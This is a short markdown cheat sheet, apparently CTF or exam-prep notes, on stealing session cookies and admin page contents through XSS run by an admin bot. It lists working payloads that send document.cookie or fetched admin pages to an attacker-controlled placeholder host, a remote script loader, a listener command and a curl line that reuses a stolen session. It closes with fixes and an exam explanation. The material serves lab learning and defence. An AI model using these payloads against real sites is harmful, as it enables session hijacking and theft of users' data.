# Stealing cookies & data with XSS

Needs: an XSS that a **victim** (admin bot) executes, and a listener you control reachable from the
victim's browser.

## 1. Listener
```bash
python scripts/xss/catch_server.py --port 8000          # logs path, query, headers, body; serves x.js
# lab: run on 80/443 from your VPN IP; or a public catcher (webhook.site, interactsh)
```
→ [tools/oob-listeners.md](../tools/oob-listeners.md)

## 2. Payloads
```html
<script>new Image().src='http://YOU:8000/c?'+encodeURIComponent(document.cookie)</script>
<img src=x onerror="fetch('http://YOU:8000/c?'+document.cookie)">
<svg onload="location='http://YOU:8000/c?'+document.cookie">
<!-- cookie is HttpOnly? read pages as the victim instead -->
<script>fetch('/admin',{credentials:'include'}).then(r=>r.text()).then(t=>fetch('http://YOU:8000/p',{method:'POST',body:t}))</script>
<!-- load a bigger script -->
<script src="http://YOU:8000/x.js"></script>
```

## 3. Use the stolen session
```bash
curl -s -b 'session=<stolen>' $T/admin | grep -o 'flag{[^}]*}'
```
Browser: DevTools → Application → Cookies → replace value → reload.

`HttpOnly` cookies can't be read by JS → act *through* the victim's browser (fetch admin pages,
submit forms) — see [csrf](csrf.md).

## Why it happens
XSS runs attacker JavaScript **in the victim's origin**, so it can read everything that origin's JS
can: `document.cookie` (if the session cookie lacks `HttpOnly`), page contents, CSRF tokens — and
send it anywhere with `fetch`/`new Image().src`.

## Fix
- Fix the XSS (output encoding). Limit the impact: `HttpOnly` session cookies (JS can't read them),
  `SameSite`, CSP with a strict `connect-src`/`img-src` to block exfiltration.

**Explain it (exam)**: "Session hijacking via XSS (CWE-79 + CWE-1004): the session cookie has no
`HttpOnly` flag, so the injected script reads `document.cookie` and sends it to our listener. Fix: fix
the XSS, HttpOnly cookies, CSP."
